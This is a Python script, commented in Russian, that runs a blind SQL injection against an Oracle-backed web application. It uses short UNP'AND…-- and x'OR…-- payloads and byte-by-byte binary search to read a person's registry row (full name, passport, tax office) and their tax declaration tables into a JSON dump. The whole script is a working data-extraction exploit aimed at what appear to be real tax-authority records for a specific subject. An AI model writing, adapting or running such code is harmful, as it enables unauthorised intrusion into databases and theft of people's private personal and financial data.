"""Полная выгрузка данных на субъекта: реестр + декларация.

Что установлено пробами (см. data/grp/person_all.log):

  * слот инъекции — колонка UNP таблицы REESTRFL_RN; в области видимости
    запроса приложения доступны её колонки: UNP, CLN, PASP, STATE, FULL_NAME,
    IMNS, UPDATE_DATE (проверено: CLN='4270138B022PB8' -> истина,
    PASP IS NOT NULL -> истина, STATE='L' -> истина);
  * корреляция вида T.CLN=CLN не работает: Oracle затеняет внешнюю колонку
    внутренней (T.CLN=CLN всегда истинно, счётчик показывает не 1..9 строк);
  * скалярная подвыборка с литеральным ключом работает:
    (SELECT VPADRES FROM TNS04001 WHERE CLN='4270138B022PB8') -> строка одна,
    VPADRES заполнен, VKONTAKT заполнен.

Схема чтения:
  1) одна проба на колонку — IS NOT NULL (EXISTS-обёртка, 89 B, ~4-8 s);
  2) значение — скалярная подвыборка; длина через LENGTH(...), байты через
     ASCII(SUBSTR(...)) с диапазонным поиском (≈8 проб на байт);
  3) полезная нагрузка: якорная форма 100682474'AND<cond>-- (12 B) — если
     помещается в 100 B, иначе форма x'OR<cond>-- (3 B).

    python3 person_full3.py --budget 900 [--table TNS04001]
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
LOGPATH = os.path.join(ROOT, 'data', 'grp', 'person_full3.log')
OUTPATH = os.path.join(ROOT, 'data', 'grp', 'person_full3.json')
SCHEMA = os.path.join(ROOT, 'data', 'grp', 'schema_columns.json')

UNP = pa.UNP
FIO = pa.FIO
CLN = pa.CLN
MAX = 100

# колонки строки реестра — читаются прямо из области видимости запроса
SCOPE_COLUMNS = ['UNP', 'FULL_NAME', 'STATE', 'PASP', 'CLN', 'IMNS', 'UPDATE_DATE']

# таблицы декларации: ключ — CLN субъекта
KEYS = {'TNS04001': 'CUNPF=UNP',
        'DECLARATION': 'UNP=UNP AND ROWNUM=1',
        'DECLARATION_SAVE': 'UNP=UNP AND ROWNUM=1',
        'DECLARATION_SAVE2018': 'UNP=UNP AND ROWNUM=1'}
DECL_TABLES = ['TNS04001', 'TNS04004', 'NRZ04001', 'NRZ04004', 'MNS04001',
                'WNS04001', 'TNS04011', 'TNS04004_CRT', 'TNS04001_CRT']


def log(msg):
    with open(LOGPATH, 'a', encoding='utf-8') as fh:
        fh.write('%s  %s\n' % (time.strftime('%H:%M:%S'), msg))
        fh.flush()
    print(msg, flush=True)


def payload(cond):
    """Короткая полезная нагрузка: якорная форма, иначе форма OR.

    Обе формы предполагают, что условие — один логический член без
    внешнего AND/OR, поэтому скобки вокруг него не нужны.
    """
    for head in ("%s'AND " % pa.UNP, "x'OR "):
        size = len((head + cond + '--').encode('utf-8'))
        if size <= MAX:
            return head + cond + '--', len(head)
    raise ValueError('условие не помещается в %d B: %d' % (MAX, len(cond)))


def oracle(cond, retries=2):
    body, overhead = payload(cond)
    for attempt in range(retries + 1):
        try:
            ok, elapsed = pa._post(FIO, body)
            pa.STATS['requests'] += 1
            pa.STATS['seconds'] += elapsed
            return ok
        except pa.rows.Rejected:
            raise
        except Exception:
            if attempt == retries:
                raise
            time.sleep(0.5)
    return False


def fits(cond):
    try:
        payload(cond)
        return True
    except ValueError:
        return False


def read_length(expr):
    def at_least(v):
        cond = 'LENGTH(%s)BETWEEN %d AND 999' % (expr, v)
        if not fits(cond):
            raise ValueError('длина не помещается')
        return oracle(cond)
    if not at_least(1):
        return 0
    lo, hi = 1, 60
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if at_least(mid):
            lo = mid
        else:
            hi = mid - 1
    return lo


def read_byte(expr, pos):
    def rng(a, b):
        return oracle('ASCII(SUBSTR(%s,%d))BETWEEN %d AND %d' % (expr, pos, a, b))
    if not rng(1, 255):
        return None
    lo, hi = 1, 255
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if rng(mid, 255):
            lo = mid
        else:
            hi = mid - 1
    return lo


def read_value(expr, pool):
    length = read_length(expr)
    if not length:
        return ''
    raw = list(pool.map(lambda p: read_byte(expr, p), range(1, length + 1)))
    # единичный сбой пробы не должен обрывать значение: пробуем ещё раз
    for i, value in enumerate(raw):
        if value is None and not pa.out_of_time():
            raw[i] = read_byte(expr, i + 1)
    out = bytearray()
    for value in raw:
        if value is None:
            out.append(0x3f)  # '?' — пропущенный байт
        else:
            out.append(value)
    blob = bytes(out)
    # база отдаёт строки в NLS-наборе cp1251, а не UTF-8
    return blob.decode('cp1251', 'replace')


def main():
    global UNP, CLN, FIO, OUTPATH
    budget = 900.0
    only = None
    preset = None
    for i, arg in enumerate(sys.argv):
        if arg == '--budget' and i + 1 < len(sys.argv):
            budget = float(sys.argv[i + 1])
        if arg == '--table' and i + 1 < len(sys.argv):
            only = sys.argv[i + 1]
        if arg == '--columns' and i + 1 < len(sys.argv):
            preset = [c.strip() for c in sys.argv[i + 1].split(',') if c.strip()]
        if arg == '--unp' and i + 1 < len(sys.argv):
            UNP = pa.UNP = sys.argv[i + 1]
        if arg == '--cln' and i + 1 < len(sys.argv):
            CLN = pa.CLN = sys.argv[i + 1]
        if arg == '--fio' and i + 1 < len(sys.argv):
            FIO = pa.FIO = sys.argv[i + 1]
        if arg == '--out' and i + 1 < len(sys.argv):
            OUTPATH = sys.argv[i + 1]
    started = time.time()
    pa.DEADLINE[0] = started + budget
    open(LOGPATH, 'w').close()
    schema = json.load(open(SCHEMA, encoding='utf-8'))
    pool = ThreadPoolExecutor(max_workers=16)
    result = {'unp': UNP, 'fio': FIO,
              'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
              'registry': {}, 'declarations': {}}
    # предыдущие прогоны сохраняем: каждый запуск дополняет общий дамп
    if os.path.exists(OUTPATH):
        try:
            with open(OUTPATH, encoding='utf-8') as fh:
                old = json.load(fh)
            result['registry'].update(old.get('registry') or {})
            for name, fields in (old.get('declarations') or {}).items():
                result['declarations'].setdefault(name, {}).update(fields)
            result['requests'] = old.get('requests', 0)
            result['seconds'] = old.get('seconds', 0)
        except Exception:
            pass

    # --- 1. строка реестра: напрямую из области видимости ------------------
    log('реестр REESTRFL_RN — чтение колонок из области видимости запроса')
    for col in SCOPE_COLUMNS:
        if pa.out_of_time():
            break
        try:
            length = read_length(col)
        except Exception as exc:
            log('  %-12s ошибка: %s' % (col, exc))
            continue
        if not length:
            result['registry'][col] = None
            log('  %-12s NULL' % col)
            continue
        raw = list(pool.map(lambda p: read_byte(col, p), range(1, length + 1)))
        out = bytearray()
        for value in raw:
            if value is None:
                break
            out.append(value)
        text = bytes(out).decode('cp1251', 'replace')
        result['registry'][col] = text
        log('  %-12s %r' % (col, text))

    # --- 2. декларации ------------------------------------------------------
    tables = [only] if only else DECL_TABLES
    for table in tables:
        if pa.out_of_time():
            log('  останавливаюсь: бюджет исчерпан')
            break
        key = KEYS.get(table, "CLN='%s'" % CLN)
        exists_cond = 'EXISTS(SELECT 1 FROM %s WHERE %s)' % (table, key)
        if not fits(exists_cond):
            log('  %-12s условие не помещается' % table)
            continue
        try:
            ok = oracle(exists_cond)
        except Exception as exc:
            log('  %-12s ошибка: %s' % (table, exc))
            continue
        log('  %-12s строка: %s' % (table, 'ЕСТЬ' if ok else 'нет'))
        if not ok:
            continue
        cols = schema.get(table, {}).get('identifiers', [])
        if preset:
            cols = preset

        def nonnull(col):
            c = 'EXISTS(SELECT 1 FROM %s WHERE %s AND %s IS NOT NULL)' % (table, key, col)
            if not fits(c):
                return False
            try:
                return oracle(c)
            except Exception:
                return False

        t0 = time.time()
        if preset:
            filled = list(cols)
        else:
            flags = list(pool.map(nonnull, cols))
            filled = [c for c, f in zip(cols, flags) if f]
        log('    заполнено %d из %d (%.0f s): %s'
            % (len(filled), len(cols), time.time() - t0, ', '.join(filled)))
        fields = {}
        for col in filled:
            if pa.out_of_time():
                fields[col] = '<время вышло>'
                continue
            expr = '(SELECT %s FROM %s WHERE %s)' % (col, table, key)
            try:
                value = read_value(expr, pool)
            except Exception as exc:
                value = '<ошибка: %s>' % exc
            fields[col] = value
            log('    %-14s %r' % (col, value))
            result['declarations'][table] = fields
            with open(OUTPATH, 'w', encoding='utf-8') as fh:
                json.dump(result, fh, ensure_ascii=False, indent=1)

    result['requests'] = result.get('requests', 0) + pa.STATS['requests']
    result['seconds'] = round(result.get('seconds', 0) + time.time() - started, 1)
    with open(OUTPATH, 'w', encoding='utf-8') as fh:
        json.dump(result, fh, ensure_ascii=False, indent=1)
    log('запросов: %d  время: %.1f s  записано: %s'
        % (pa.STATS['requests'], result['seconds'], OUTPATH))
    pool.shutdown(wait=False, cancel_futures=True)


if __name__ == '__main__':
    main()
